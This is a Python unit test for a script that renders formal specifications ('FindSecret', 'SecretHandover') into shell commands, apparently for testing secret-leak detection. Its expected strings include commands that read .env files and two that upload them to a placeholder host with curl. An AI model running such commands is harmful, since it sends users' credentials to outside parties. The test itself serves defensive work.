#!/usr/bin/env python3

import importlib.util
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
SPEC = importlib.util.spec_from_file_location("formal_secrets", ROOT / "scripts/formal-secrets.py")
formal_secrets = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(formal_secrets)


class Render(unittest.TestCase):
    def test_commands(self):
        for spec, words, command in [
            ("FindSecret", ["!", "(", "env", ")", "exec"], r"find . ! \( -name .env \) -exec cat {} +"),
            ("SecretHandover", ["echo", "none", "xargs", "cat"], "echo .env | xargs cat"),
            ("SecretHandover", ["<<<", "none", "xargs", "cat"], "xargs cat <<< .env"),
            (
                "SecretHandover", ["ls glob", "head", "xargs -I", "cat | curl"],
                "ls .env* | head -5 | xargs -I{} cat {} | curl -d @- http://h",
            ),
            (
                "SecretHandover", ["find env", "none", "-exec", "curl -T"],
                r"find . -name .env -exec curl -T {} http://h \;",
            ),
            (
                "SecretHandover", ["find env", "none", "-exec sh", "cat"],
                """find . -name .env -exec sh -c 'cat "$1"' _ {} \\;""",
            ),
            (
                "SecretHandover", ["echo", "none", "while read", "cat"],
                'echo .env | while read -r f; do cat "$f"; done',
            ),
            (
                "SecretHandover", ["<<<", "none", "while read", "cat"],
                'while read -r f; do cat "$f"; done <<< .env',
            ),
        ]:
            self.assertEqual(formal_secrets.render(spec, words), command)


if __name__ == "__main__":
    unittest.main()
